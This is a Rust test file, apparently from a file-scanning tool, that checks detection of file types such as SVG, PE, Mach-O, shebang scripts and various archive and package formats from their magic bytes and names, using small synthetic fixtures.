use super::archive::ZipNames;
use super::markup::{attribute_value, decode_char_refs};
use super::*;
use crate::fileid::testutil::{bzip2, gzip, lzma, tar, xz, zstd};

fn gzip_tar(members: &[(&str, &[u8])]) -> Vec<u8> {
    gzip(&tar(members))
}

fn zstd_tar(members: &[(&str, &[u8])]) -> Vec<u8> {
    zstd(&tar(members))
}

/// The signature stage alone, as [`super::detect_from_sniff`] runs it.
fn detect_from_content(path: &Path, data: &[u8]) -> Option<Found> {
    detect_from_sniff(&Sniff::new(path, data))
}

/// [`classify_pk`] of `data` under the name `path`.
fn classify_named(path: &Path, data: &[u8]) -> FileType {
    classify_pk(&Sniff::new(path, data))
}

fn is_svg(data: &[u8]) -> bool {
    detect_xml(data).map(|(ft, _)| ft) == Some(FileType::Svg)
}

#[test]
fn svg_root_needs_a_doctype_that_names_svg() {
    // The `<!DOCTYPE …>` allowance exists for `<!DOCTYPE svg PUBLIC …>`.
    // Accepting any doctype and then hunting for `<svg` in the first
    // kilobyte typed every HTML page with an inline icon as an image,
    // which skipped every HTML rule for it.
    assert!(is_svg(
        b"<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"x\">\n<svg xmlns=\"x\"/>"
    ));
    assert!(!is_svg(b"<!DOCTYPE html>\n<svg xmlns=\"x\"></svg>"));
    // A `<?xml` prolog is still a legitimate preamble for a real SVG.
    assert!(is_svg(b"<?xml version=\"1.0\"?>\n<svg xmlns=\"x\"/>"));
}

#[test]
fn svg_root_yields_to_an_enclosing_html_element() {
    // XHTML reaches the prolog branch, so the doctype check alone does
    // not settle it. An `<html>` ahead of the `<svg>` does.
    assert!(!is_svg(
        b"<?xml version=\"1.0\"?>\n<html xmlns=\"x\"><body><svg width=\"9\"></svg>"
    ));
    assert!(!is_svg(b"<!DOCTYPE svg><html><svg ></svg>"));
}

#[test]
fn svg_root_ignores_a_document_with_no_svg_at_all() {
    assert!(!is_svg(b"<?xml version=\"1.0\"?>\n<rss version=\"2.0\">"));
    assert!(!is_svg(b"plain text"));
}

#[test]
fn elf_magic() {
    let data = b"\x7fELF\x02\x01\x01\x00";
    let (ft, src) = detect_from_content(Path::new("a.out"), data).unwrap();
    assert_eq!(ft, FileType::Elf);
    assert_eq!(src, DetectionSource::Magic);
}

#[test]
fn icon_magic_requires_an_image_outside_the_directory() {
    let path = Path::new("asset.bin");
    let mut icon = vec![0u8; 62];
    icon[..6].copy_from_slice(&[0, 0, 1, 0, 1, 0]);
    icon[6..10].copy_from_slice(&[16, 16, 0, 0]);
    icon[14..18].copy_from_slice(&40u32.to_le_bytes());
    icon[18..22].copy_from_slice(&22u32.to_le_bytes());
    icon[22..26].copy_from_slice(&40u32.to_le_bytes());
    assert_eq!(
        detect_from_content(path, &icon),
        Some((FileType::Ico, DetectionSource::Magic))
    );
    icon[2] = 2;
    assert_eq!(
        detect_from_content(path, &icon),
        Some((FileType::Ico, DetectionSource::Magic))
    );
    // A glTF index buffer has a plausible directory but no image behind it.
    let mut indices = icon.clone();
    indices[22..26].copy_from_slice(&0x0002_0001u32.to_le_bytes());
    assert!(!matches!(
        detect_from_content(path, &indices),
        Some((FileType::Ico, _))
    ));
    icon[18..22].copy_from_slice(&6u32.to_le_bytes());
    assert!(!matches!(
        detect_from_content(path, &icon),
        Some((FileType::Ico, _))
    ));

    let mut resource_fork = vec![0u8; 0x10132];
    let header = [
        0, 0, 1, 0, // data starts at 0x100
        0, 1, 1, 0, // map starts at 0x10100
        0, 1, 0, 0, // 0x10000 bytes of data
        0, 0, 0, 50, // map length
    ];
    resource_fork[..16].copy_from_slice(&header);
    resource_fork[0x10100..0x10110].copy_from_slice(&header);
    assert!(!matches!(
        detect_from_content(Path::new("asset.rsrc"), &resource_fork),
        Some((FileType::Ico, _))
    ));
}

#[test]
fn pe_magic() {
    let mut data = vec![0u8; 0x44];
    data[..2].copy_from_slice(b"MZ");
    data[0x3c] = 0x40;
    data[0x40..].copy_from_slice(b"PE\0\0");
    let (ft, _) = detect_from_content(Path::new("app.exe"), &data).unwrap();
    assert_eq!(ft, FileType::Pe);
    // A truncated header and MZ-prefixed text are not PE.
    for data in [
        &b"MZ\x90\x00\x03\x00\x00\x00"[..],
        b"MZ is a nice prefix for prose\n",
    ] {
        assert_ne!(
            detect_from_content(Path::new("app.exe"), data).map(|(ft, _)| ft),
            Some(FileType::Pe)
        );
    }
}

#[test]
fn macho_64() {
    let data = [0xCF, 0xFA, 0xED, 0xFE, 0, 0, 0, 0];
    let (ft, _) = detect_from_content(Path::new("binary"), &data).unwrap();
    assert_eq!(ft, FileType::MachO);
}

#[test]
fn java_class_vs_macho_fat() {
    let java = [0xCA, 0xFE, 0xBA, 0xBE, 0x00, 0x00, 0x00, 52];
    let (ft, _) = detect_from_content(Path::new("Main.class"), &java).unwrap();
    assert_eq!(ft, FileType::JavaClass);

    let macho = [0xCA, 0xFE, 0xBA, 0xBE, 0x00, 0x00, 0x00, 0x02];
    let (ft, _) = detect_from_content(Path::new("universal"), &macho).unwrap();
    assert_eq!(ft, FileType::MachO);
}

/// Junk file shaped like CAFEBABE whose `major_version` falls
/// outside the Java range AND whose `nfat_arch` is implausibly
/// large. Pre-fix, this classified as Mach-O and the fat parser
/// then sliced with a multi-gigabyte start offset → panic. We now
/// treat it as a Java class so the lenient class parser handles
/// it (and bails cleanly when the body doesn't match).
#[test]
fn cafebabe_with_implausible_nfat_arch_falls_back_to_java() {
    // bytes[4..8] = 0x4D 0x11 0xAB 0xD4 — nfat_arch ≈ 1.29 billion
    // and major_version = 0xABD4 (44_000), both outside their
    // respective sane ranges.
    let junk = [0xCA, 0xFE, 0xBA, 0xBE, 0x4D, 0x11, 0xAB, 0xD4];
    let (ft, _) = detect_from_content(Path::new("anon.class"), &junk).unwrap();
    assert_eq!(ft, FileType::JavaClass);
}

#[test]
fn shebang_bash() {
    let data = b"#!/bin/bash\necho hello\n";
    let (ft, src) = detect_from_content(Path::new("script"), data).unwrap();
    assert_eq!(ft, FileType::Shell);
    assert_eq!(src, DetectionSource::Shebang);
}

#[test]
fn shebang_after_blank_lines() {
    let data = b"\n\n#!/bin/bash\nset -e\necho hello\n";
    let (ft, src) = detect_from_content(Path::new("linux"), data).unwrap();
    assert_eq!(ft, FileType::Shell);
    assert_eq!(src, DetectionSource::Shebang);

    let padded = [&[b' '; 80][..], b"#!/bin/sh\necho hi\n"].concat();
    assert!(
        detect_from_content(Path::new("x"), &padded)
            .is_none_or(|(_, src)| src != DetectionSource::Shebang)
    );
}

#[test]
fn shebang_python() {
    let data = b"#!/usr/bin/env python3\nimport sys\n";
    let (ft, src) = detect_from_content(Path::new("tool"), data).unwrap();
    assert_eq!(ft, FileType::Python);
    assert_eq!(src, DetectionSource::Shebang);
}

#[test]
fn shebang_env_with_flags() {
    let data = b"#!/usr/bin/env python3 -u\nimport sys\n";
    let (ft, _) = detect_from_content(Path::new("tool"), data).unwrap();
    assert_eq!(ft, FileType::Python);
}

#[test]
fn shebang_direct_path() {
    let data = b"#!/usr/local/bin/perl\nuse strict;\n";
    let (ft, _) = detect_from_content(Path::new("script"), data).unwrap();
    assert_eq!(ft, FileType::Perl);
}

#[test]
fn shebang_node() {
    let data = b"#!/usr/bin/env node\nconsole.log('hi');\n";
    let (ft, _) = detect_from_content(Path::new("script"), data).unwrap();
    assert_eq!(ft, FileType::JavaScript);
}

/// Shebang lines that named their interpreter but were left untyped, so
/// every language-gated rule skipped the script.
#[test]
fn shebang_variants() {
    let cases: &[(&[u8], FileType)] = &[
        // CRLF line endings: the `\r` is not part of the interpreter name.
        (b"#!/usr/bin/perl\r\nuse Socket;\r\n", FileType::Perl),
        (b"#!/bin/bash\r\necho hi\r\n", FileType::Shell),
        (b"#!/usr/bin/env python3\r\nimport os\r\n", FileType::Python),
        (
            b"\xEF\xBB\xBF#!/usr/bin/perl\r\nuse Socket;\r\n",
            FileType::Perl,
        ),
        (b"\xEF\xBB\xBF#!/bin/bash\r\necho hi\r\n", FileType::Shell),
        // A `/` in an argument is not the interpreter path.
        (b"#!/usr/bin/perl -I/opt/lib\nuse Socket;\n", FileType::Perl),
        (b"#!/bin/bash --rcfile /etc/x\necho hi\n", FileType::Shell),
        // env is found by basename, after whitespace, with its options.
        (b"#!/usr/local/bin/env perl\n", FileType::Perl),
        (b"#!/bin/env ruby\n", FileType::Ruby),
        (b"#! /usr/bin/env perl\n", FileType::Perl),
        (b"#!/usr/bin/env -S perl -w\n", FileType::Perl),
        (b"#!/usr/bin/env -u HOME LANG=C perl\n", FileType::Perl),
        (b"#!/bin/busybox sh\n", FileType::Shell),
        // Versioned interpreter names.
        (b"#!/usr/bin/perl5.36\n", FileType::Perl),
        (b"#!/usr/bin/python3.11\n", FileType::Python),
        (b"#!/usr/bin/ksh93\n", FileType::Shell),
        // Interpreters for types that already existed.
        (b"#!/usr/bin/env pwsh\n", FileType::PowerShell),
        (
            b"#!/usr/bin/osascript\ndo shell script \"id\"\n",
            FileType::AppleScript,
        ),
        (
            b"#!/usr/bin/osascript -l JavaScript\nApplication('Finder')\n",
            FileType::JavaScript,
        ),
    ];
    for (data, want) in cases {
        let got = detect_from_content(Path::new("script"), data);
        assert_eq!(
            got,
            Some((*want, DetectionSource::Shebang)),
            "{}",
            String::from_utf8_lossy(data).escape_debug()
        );
    }
}

#[test]
fn png_magic() {
    let data = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR";
    let (ft, _) = detect_from_content(Path::new("image.png"), data).unwrap();
    assert_eq!(ft, FileType::Png);
}

#[test]
fn jpeg_magic() {
    let data = [0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
    let (ft, _) = detect_from_content(Path::new("photo.jpg"), &data).unwrap();
    assert_eq!(ft, FileType::Jpeg);
}

#[test]
fn ole2_magic() {
    let mut data = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
    data.extend_from_slice(&[0; 100]);
    let (ft, _) = detect_from_content(Path::new("doc.doc"), &data).unwrap();
    assert_eq!(ft, FileType::OleDoc);
    let (ft, _) = detect_from_content(Path::new("setup.msi"), &data).unwrap();
    assert_eq!(ft, FileType::Msi);
    let (ft, _) = detect_from_content(Path::new("patch.msp"), &data).unwrap();
    assert_eq!(ft, FileType::Msi);
    let (ft, _) = detect_from_content(Path::new("custom.mst"), &data).unwrap();
    assert_eq!(ft, FileType::Msi);
}

#[test]
fn plist_xml() {
    let data = b"<?xml version=\"1.0\"?>\n<!DOCTYPE plist PUBLIC>";
    let (ft, _) = detect_from_content(Path::new("Info.plist"), data).unwrap();
    assert_eq!(ft, FileType::Plist);
}

#[test]
fn nib_archive() {
    let data = b"NIBArchive\x01\x00\x00\x00\x0a\x00\x00\x00";
    let (ft, src) = detect_from_content(Path::new("MainMenu.nib"), data).unwrap();
    assert_eq!(ft, FileType::Nib);
    assert_eq!(src, DetectionSource::Magic);
    // The magic alone identifies it; the name is not consulted.
    let (ft, _) = detect_from_content(Path::new("payload.bin"), data).unwrap();
    assert_eq!(ft, FileType::Nib);
}

#[test]
fn nib_keyed_archive_types_as_plist() {
    // A keyed-archive nib (NSKeyedArchiver bplist inside an older nib
    // bundle) is still a plain property list on disk, regardless of the
    // `.nib` extension -- type it Plist so plist-aware rules can address
    // it. Only the distinct NIBArchive binary format keeps FileType::Nib.
    let data = b"bplist00\x00\x00\x00\x00";
    let (ft, _) = detect_from_content(Path::new("keyedobjects.nib"), data).unwrap();
    assert_eq!(ft, FileType::Plist);
    let (ft, _) = detect_from_content(Path::new("Objects.NIB"), data).unwrap();
    assert_eq!(ft, FileType::Plist);
    let (ft, _) = detect_from_content(Path::new("prefs"), data).unwrap();
    assert_eq!(ft, FileType::Plist);
}

#[test]
fn plist_binary() {
    let data = b"bplist00\x00\x00\x00\x00";
    let (ft, _) = detect_from_content(Path::new("prefs"), data).unwrap();
    assert_eq!(ft, FileType::Plist);
}

#[test]
fn rar_archive() {
    let data = b"Rar!\x1a\x07\x01\x00";
    let (ft, _) = detect_from_content(Path::new("archive.rar"), data).unwrap();
    assert_eq!(ft, FileType::Rar);
}

/// Build a Unix `ar` archive from `(member_name, data)` pairs.
fn ar_archive(members: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = b"!<arch>\n".to_vec();
    for (name, data) in members {
        let header = format!(
            "{:<16}{:<12}{:<6}{:<6}{:<8}{:<10}",
            name,
            "0",
            "0",
            "0",
            "100644",
            data.len()
        );
        out.extend_from_slice(header.as_bytes());
        out.extend_from_slice(b"`\n");
        out.extend_from_slice(data);
        if data.len() % 2 == 1 {
            out.push(b'\n'); // members are 2-byte aligned
        }
    }
    out
}

#[test]
fn ar_debian_binary_is_deb() {
    // A `.deb` always leads with the `debian-binary` member. Detect by
    // magic alone (extensionless path) to exercise the member peek.
    let deb = ar_archive(&[("debian-binary", b"2.0\n"), ("control.tar.gz", b"xx")]);
    let (ft, _) = detect_from_content(Path::new("mystery"), &deb).unwrap();
    assert_eq!(ft, FileType::Deb);

    // GNU `ar` slash-terminates member names; still a Deb.
    let deb_slash = ar_archive(&[("debian-binary/", b"2.0\n")]);
    let (ft, _) = detect_from_content(Path::new("mystery"), &deb_slash).unwrap();
    assert_eq!(ft, FileType::Deb);
}

#[test]
fn ar_static_library_is_not_deb() {
    // A static library (.a) leads with a symbol table (`/`) or an object
    // member — never `debian-binary`. It must NOT be mis-typed as `Deb`
    // (which sent libcurl.a et al. down the Debian-package extractor and
    // exposed their object bytes to archive-family content rules).
    let lib = ar_archive(&[("/", b"symtab.."), ("curl_ftp.o/", b"\x7fELF....")]);
    let (ft, _) = detect_from_content(Path::new("mystery"), &lib).unwrap();
    assert_eq!(ft, FileType::StaticLib);
}

#[test]
fn gzip_plain() {
    let data = [0x1f, 0x8b, 0x08, 0x00];
    let (ft, _) = detect_from_content(Path::new("data.gz"), &data).unwrap();
    assert_eq!(ft, FileType::Gz);
}

#[test]
fn gzip_tar_by_name() {
    let data = [0x1f, 0x8b, 0x08, 0x00];
    let (ft, _) = detect_from_content(Path::new("data.tar.gz"), &data).unwrap();
    assert_eq!(ft, FileType::TarGz);
}

#[test]
fn zip_archive() {
    let data = b"PK\x03\x04some content here";
    let (ft, _) = detect_from_content(Path::new("data.zip"), data).unwrap();
    assert_eq!(ft, FileType::Zip);
}

#[test]
fn cab_archive() {
    let data = b"MSCF\x00\x00\x00\x00cabinet content";
    let (ft, _) = detect_from_content(Path::new("archive.cab"), data).unwrap();
    assert_eq!(ft, FileType::Cab);
}

#[test]
fn dex_bytecode() {
    let data = b"dex\n035\0payload";
    let (ft, _) = detect_from_content(Path::new("classes.dex"), data).unwrap();
    assert_eq!(ft, FileType::Dex);
}

#[test]
fn jar_detected_as_jar() {
    let data = b"PK\x03\x04jar content here";
    let (ft, _) = detect_from_content(Path::new("lib.jar"), data).unwrap();
    assert_eq!(ft, FileType::Jar);
}

#[test]
fn apk_android_is_zip() {
    // `.apk` + ZIP magic → Android package (never the Alpine gzip form).
    let data = b"PK\x03\x04android apk content";
    let (ft, _) = detect_from_content(Path::new("app.apk"), data).unwrap();
    assert_eq!(ft, FileType::ApkAndroid);
}

#[test]
fn apk_alpine_is_gzip_tar() {
    // `.apk` + gzip magic → Alpine package, disambiguated from Android by
    // container magic alone (no member peek).
    let data = [0x1f, 0x8b, 0x08, 0x00];
    let (ft, _) = detect_from_content(Path::new("musl-1.2.4.apk"), &data).unwrap();
    assert_eq!(ft, FileType::ApkAlpine);
}

#[test]
fn macos_pkg_is_xar() {
    let data = b"xar!\x00\x1c\x00\x01";
    let (ft, _) = detect_from_content(Path::new("installer.pkg"), data).unwrap();
    assert_eq!(ft, FileType::PkgMacos);
}

#[test]
fn ooxml_by_extension() {
    // With the OPC marker the extension is believed; without it the file
    // is what it is, which is a zip.
    let data = b"PK\x03\x04[Content_Types].xml";
    let (ft, _) = detect_from_content(Path::new("report.docx"), data).unwrap();
    assert_eq!(ft, FileType::Ooxml);
    let plain = b"PK\x03\x04some office content";
    let (ft, _) = detect_from_content(Path::new("report.docx"), plain).unwrap();
    assert_eq!(ft, FileType::Zip);
}

#[test]
fn ooxml_by_content_types() {
    let mut data = b"PK\x03\x04".to_vec();
    data.extend_from_slice(b"[Content_Types].xml");
    let (ft, _) = detect_from_content(Path::new("report.txt"), &data).unwrap();
    assert_eq!(ft, FileType::Ooxml);
}

#[test]
fn vsix_by_manifest_without_extension() {
    let mut data = b"PK\x03\x04".to_vec();
    data.extend_from_slice(b"extension.vsixmanifest\0[Content_Types].xml");
    let (ft, _) = detect_from_content(Path::new("artifact.sample"), &data).unwrap();
    assert_eq!(ft, FileType::Vsix);
}

#[test]
fn msix_by_manifest_without_extension() {
    let zip = zip_of(&[
        ("PythonRuntime/python.exe", b"MZ"),
        ("AppxManifest.xml", b"<Package/>"),
        ("[Content_Types].xml", b"<Types/>"),
        ("AppxSignature.p7x", b""),
    ]);
    assert_eq!(
        classify_named(Path::new("FkSA3WUIlyfC"), &zip),
        FileType::Zip
    );
    let bundle = zip_of(&[
        ("AppxMetadata/AppxBundleManifest.xml", b"<Bundle/>"),
        ("[Content_Types].xml", b"<Types/>"),
    ]);
    assert_eq!(
        classify_named(Path::new("bundle.bin"), &bundle),
        FileType::Zip
    );
}

#[test]
fn msix_bundle_manifest_past_the_entry_cap_is_still_a_zip() {
    let mut entries: Vec<(String, &[u8])> = (0..ZipNames::MAX_ENTRIES + 10)
        .map(|i| (format!("App_{i}.msix"), &b""[..]))
        .collect();
    entries.push(("AppxMetadata/AppxBundleManifest.xml".into(), b"<Bundle/>"));
    entries.push(("[Content_Types].xml".into(), b"<Types/>"));
    let refs: Vec<(&str, &[u8])> = entries.iter().map(|(n, b)| (n.as_str(), *b)).collect();
    let zip = zip_of(&refs);
    assert_eq!(classify_named(Path::new("bundle"), &zip), FileType::Zip);
}

/// The APPX marker must not pull a real Office document out of Ooxml.
#[test]
fn office_document_without_appx_manifest_stays_ooxml() {
    let docx = zip_of(&[
        ("[Content_Types].xml", b"<Types/>"),
        ("word/document.xml", b"<w:document/>"),
    ]);
    assert_eq!(classify_named(Path::new("report"), &docx), FileType::Ooxml);
}

#[test]
fn msix_manifest_past_the_entry_cap_is_still_a_zip() {
    let mut entries: Vec<(String, &[u8])> = (0..ZipNames::MAX_ENTRIES + 10)
        .map(|i| (format!("VFS/f{i}.pyc"), &b""[..]))
        .collect();
    entries.push(("AppxManifest.xml".into(), b"<Package/>"));
    entries.push(("[Content_Types].xml".into(), b"<Types/>"));
    let refs: Vec<(&str, &[u8])> = entries.iter().map(|(n, b)| (n.as_str(), *b)).collect();
    let zip = zip_of(&refs);
    assert_eq!(
        classify_named(Path::new("FkSA3WUIlyfC"), &zip),
        FileType::Zip
    );
}

#[test]
fn php_opening_tag() {
    let data = b"<?php\necho 'hello';\n";
    let (ft, _) = detect_from_content(Path::new("page"), data).unwrap();
    assert_eq!(ft, FileType::Php);
}

#[test]
fn tampered_pe() {
    let mut data = vec![0x00; 256];
    data[5] = b'M';
    data[6] = b'Z';
    let e_lfanew: u32 = 0x80;
    data[5 + 0x3C] = (e_lfanew & 0xFF) as u8;
    data[5 + 0x3D] = 0;
    data[5 + 0x3E] = 0;
    data[5 + 0x3F] = 0;
    let pe_sig_offset = 5 + e_lfanew as usize;
    if pe_sig_offset + 4 <= data.len() {
        data[pe_sig_offset] = b'P';
        data[pe_sig_offset + 1] = b'E';
        data[pe_sig_offset + 2] = 0;
        data[pe_sig_offset + 3] = 0;
    }
    let (ft, _) = detect_from_content(Path::new("suspicious"), &data).unwrap();
    assert_eq!(ft, FileType::Pe);
}

#[test]
fn lnk_magic() {
    let mut data = LNK_MAGIC.to_vec();
    data.extend_from_slice(&[0; 100]);
    let (ft, _) = detect_from_content(Path::new("shortcut.lnk"), &data).unwrap();
    assert_eq!(ft, FileType::Lnk);
}

#[test]
fn python_bytecode() {
    let data = [0x42, 0x0D, 0x0D, 0x0A, 0x00, 0x00, 0x00, 0x00];
    let (ft, _) = detect_from_content(Path::new("module.pyc"), &data).unwrap();
    assert_eq!(ft, FileType::PythonBytecode);
}

#[test]
fn beam_bytecode() {
    // IFF container: `FOR1` <u32 size> `BEAM`
    let data = *b"FOR1\x00\x00\x40\x08BEAMAtU8";
    let (ft, src) = detect_from_content(Path::new("gb_trees.beam"), &data).unwrap();
    assert_eq!(ft, FileType::Beam);
    assert_eq!(src, DetectionSource::Magic);
}

#[test]
fn for1_without_beam_is_not_beam() {
    // `FOR1` IFF header for a non-BEAM form (e.g. AIFF would be `FORM`) must not match.
    let data = *b"FOR1\x00\x00\x00\x08AIFFxxxx";
    assert!(detect_from_content(Path::new("x"), &data).is_none());
}

#[test]
fn zstd_archive() {
    let data = [0x28, 0xB5, 0x2F, 0xFD, 0x00, 0x00];
    let (ft, _) = detect_from_content(Path::new("data.zst"), &data).unwrap();
    assert_eq!(ft, FileType::Zst);
}

#[test]
fn freebsd_pkg_zstd_archive() {
    let data = {
        let mut tar = tar::Builder::new(Vec::new());
        let mut h = tar::Header::new_ustar();
        h.set_path("+COMPACT_MANIFEST").unwrap();
        h.set_size(7);
        h.set_cksum();
        tar.append(&h, &b"payload"[..]).unwrap();
        zstd::encode_all(&tar.into_inner().unwrap()[..], 3).unwrap()
    };
    let (ft, _) = detect_from_content(Path::new("BerkeleyGW-4.0_2.pkg"), &data).unwrap();
    assert_eq!(ft, FileType::PkgFreebsd);
}

#[test]
fn python_sdist_detected_by_pkg_info() {
    let gz = gzip_tar(&[
        ("requests-2.31.0/setup.py", b"setup()"),
        ("requests-2.31.0/requests/__init__.py", b"# pkg"),
        (
            "requests-2.31.0/PKG-INFO",
            b"Metadata-Version: 2.1\nName: requests\nVersion: 2.31.0\n",
        ),
    ]);
    let (ft, _) = detect_from_content(Path::new("requests-2.31.0.tar.gz"), &gz).unwrap();
    assert_eq!(ft, FileType::PythonSdist);

    // The metadata has to name the root it sits under; the file name alone
    // is no identity. The root spells a normalized name.
    for (root, metadata) in [
        ("requests-2.31.0", &b"Name: requests\n"[..]),
        (
            "requests-2.31.0",
            b"Metadata-Version: 2.1\nName: other\nVersion: 2.31.0\n",
        ),
        (
            "requests-2.31.0",
            b"Metadata-Version: 2.1\nName: requests\nVersion: 2.31.1\n",
        ),
    ] {
        let gz = gzip_tar(&[(&format!("{root}/PKG-INFO"), metadata)]);
        let (ft, _) = detect_from_content(Path::new("blob"), &gz).unwrap();
        assert_eq!(ft, FileType::TarGz, "{metadata:?}");
    }
    let gz = gzip_tar(&[(
        "zope_interface-6.0/PKG-INFO",
        b"Metadata-Version: 2.1\nName: zope.interface\nVersion: 6.0\n",
    )]);
    let (ft, _) = detect_from_content(Path::new("blob"), &gz).unwrap();
    assert_eq!(ft, FileType::PythonSdist);

    // A single-rooted gzip tar without PKG-INFO stays a generic tar.gz.
    let plain = gzip_tar(&[("proj-1.0/README", b"hi"), ("proj-1.0/main.c", b"int")]);
    let (ft, _) = detect_from_content(Path::new("proj-1.0.tar.gz"), &plain).unwrap();
    assert_eq!(ft, FileType::TarGz);
}

#[test]
fn python_sdist_pkg_info_may_follow_large_source_tree() {
    let padding = vec![0u8; (8 << 20) + 1];
    let gz = gzip_tar(&[
        ("generated-1.0/src/generated/client.py", &padding),
        (
            "generated-1.0/PKG-INFO",
            b"Metadata-Version: 2.1\nName: generated\nVersion: 1.0\n",
        ),
    ]);
    let (ft, _) = detect_from_content(Path::new("content-addressed.sample"), &gz).unwrap();
    assert_eq!(ft, FileType::PythonSdist);
}

#[test]
fn arch_pkg_non_zstd_by_extension() {
    // The `.pkg.tar.{xz,gz}` extension is Arch-specific; content can't always
    // be read (no xz decompressor), so the extension is authoritative.
    let gz = gzip_tar(&[
        (".PKGINFO", b"pkgname = foo\n"),
        ("usr/bin/foo", b"\x7fELF"),
    ]);
    let (ft, _) = detect_from_content(Path::new("foo-1.0-1-x86_64.pkg.tar.gz"), &gz).unwrap();
    assert_eq!(ft, FileType::PkgArch);

    let xz = b"\xfd7zXZ\x00\x00\x00rest-of-stream";
    let (ft, _) = detect_from_content(Path::new("foo-1.0-1-x86_64.pkg.tar.xz"), xz).unwrap();
    assert_eq!(ft, FileType::PkgArch);
}

#[test]
fn oci_layout_and_docker_save_detected() {
    // OCI image layout: oci-layout + index.json.
    let oci = tar(&[
        ("oci-layout", br#"{"imageLayoutVersion":"1.0.0"}"#),
        ("index.json", br#"{"manifests":[]}"#),
        ("blobs/sha256/abc", b"blob"),
    ]);
    let (ft, _) = detect_from_content(Path::new("image.tar"), &oci).unwrap();
    assert_eq!(ft, FileType::OciImage);

    // docker save bundle: manifest.json + a layer tar.
    let docker = tar(&[
        ("deadbeef/layer.tar", b"layer"),
        ("config.json", b"{}"),
        ("manifest.json", br#"[{"RepoTags":["x:1"]}]"#),
    ]);
    let (ft, _) = detect_from_content(Path::new("saved.tar"), &docker).unwrap();
    assert_eq!(ft, FileType::OciImage);

    // A plain tar with neither marker pair is a generic tar. The type is
    // the guarantee that matters (an OCI bundle is not a plain tar), not
    // the stage that supplies it.
    let plain = tar(&[("README", b"hi"), ("src/main.rs", b"fn main(){}")]);
    let (ft, _) = detect_from_content(Path::new("plain.tar"), &plain).unwrap();
    assert_eq!(ft, FileType::Tar);
}

#[test]
fn ustar_tar_detected_regardless_of_extension() {
    // The ustar signature at offset 257 identifies a tar on its own, so a
    // tar is walked whatever it is named: a release tarball renamed
    // `<sha256>.bin` still has its members read.
    let plain = tar(&[("README", b"hi"), ("src/main.rs", b"fn main(){}")]);
    for name in ["payload.bin", "image.png", "noextension"] {
        let (ft, src) = detect_from_content(Path::new(name), &plain)
            .unwrap_or_else(|| panic!("{name} was not detected as a tar"));
        assert_eq!(ft, FileType::Tar, "{name}");
        assert_eq!(src, DetectionSource::Magic, "{name}");
    }

    // `.gem` is also an uncompressed ustar tar and has no magic of its
    // own, so the extension must keep naming it.
    assert!(!matches!(
        detect_from_content(Path::new("rails.gem"), &plain),
        Some((FileType::Tar, _))
    ));
}

#[test]
fn pkg_zstd_without_manifest_is_not_freebsd() {
    // A `.pkg`-named zstd stream whose leading bytes aren't the FreeBSD
    // manifest marker must not be claimed as a FreeBSD package.
    let data = zstd::encode_all(&b"usr/local/bin/whatever\0payload"[..], 3).unwrap();
    let (ft, _) = detect_from_content(Path::new("notpkg.pkg"), &data).unwrap();
    assert_eq!(ft, FileType::Zst);
}

#[test]
fn crate_is_gzip_tar() {
    // `.crate` is cargo-specific; gzip magic + extension suffices.
    let data = [0x1f, 0x8b, 0x08, 0x00];
    let (ft, _) = detect_from_content(Path::new("serde-1.0.0.crate"), &data).unwrap();
    assert_eq!(ft, FileType::Crate);
}

#[test]
fn npm_tgz_detected_by_package_prefix() {
    // npm tarballs put everything under `package/`; build a real gzip tar
    // so the marker peek runs.
    let mut tar = Vec::new();
    {
        let mut b = tar::Builder::new(&mut tar);
        // macOS `tar` smuggles an AppleDouble `._package` sidecar in as the
        // first entry; the peek must skip it rather than bail.
        let mut sidecar = tar::Header::new_ustar();
        sidecar.set_path("._package").unwrap();
        sidecar.set_size(0);
        sidecar.set_cksum();
        b.append(&sidecar, std::io::empty()).unwrap();
        // Real `tar` emits the `package/` directory entry first; the peek
        // must tolerate it (its path arrives without the trailing slash).
        let mut dir = tar::Header::new_ustar();
        dir.set_path("package/").unwrap();
        dir.set_size(0);
        dir.set_entry_type(tar::EntryType::Directory);
        dir.set_cksum();
        b.append(&dir, std::io::empty()).unwrap();
        let body = br#"{"name":"demo","version":"1.0.0"}"#;
        let mut h = tar::Header::new_ustar();
        h.set_path("package/package.json").unwrap();
        h.set_size(body.len() as u64);
        h.set_cksum();
        b.append(&h, &body[..]).unwrap();
        b.finish().unwrap();
    }
    let gz = {
        use std::io::Write;
        let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        e.write_all(&tar).unwrap();
        e.finish().unwrap()
    };
    let (ft, _) = detect_from_content(Path::new("demo-1.0.0.tgz"), &gz).unwrap();
    assert_eq!(ft, FileType::Npm);

    // A `.tgz` without the `package/` layout stays a generic gzip tar.
    let plain = gzip_tar(&[("README", b"hi"), ("src/main.c", b"int")]);
    let (ft, _) = detect_from_content(Path::new("blob.tgz"), &plain).unwrap();
    assert_eq!(ft, FileType::TarGz);

    // One that decodes to something other than a tar is a plain gzip,
    // whatever it is called: the content has spoken.
    let not_tar = {
        use std::io::Write;
        let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        e.write_all(b"not a tar").unwrap();
        e.finish().unwrap()
    };
    let (ft, _) = detect_from_content(Path::new("blob.tgz"), &not_tar).unwrap();
    assert_eq!(ft, FileType::Gz);
}

#[test]
fn npm_tgz_with_manifest_after_source_tree() {
    // Some packers order `package/package.json` after the whole source
    // tree instead of near the front. Detection must still scan past those
    // entries rather than give up on a fixed member budget.
    let mut tar = Vec::new();
    {
        let mut b = tar::Builder::new(&mut tar);
        for i in 0..40 {
            let body = b"// source\n";
            let mut h = tar::Header::new_ustar();
            h.set_path(format!("package/lib/file{i}.js")).unwrap();
            h.set_size(body.len() as u64);
            h.set_cksum();
            b.append(&h, &body[..]).unwrap();
        }
        let body = br#"{"name":"demo","version":"1.0.0"}"#;
        let mut h = tar::Header::new_ustar();
        h.set_path("package/package.json").unwrap();
        h.set_size(body.len() as u64);
        h.set_cksum();
        b.append(&h, &body[..]).unwrap();
        b.finish().unwrap();
    }
    let gz = {
        use std::io::Write;
        let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        e.write_all(&tar).unwrap();
        e.finish().unwrap()
    };
    let (ft, _) = detect_from_content(Path::new("demo-1.0.0.tgz"), &gz).unwrap();
    assert_eq!(ft, FileType::Npm);
}

#[test]
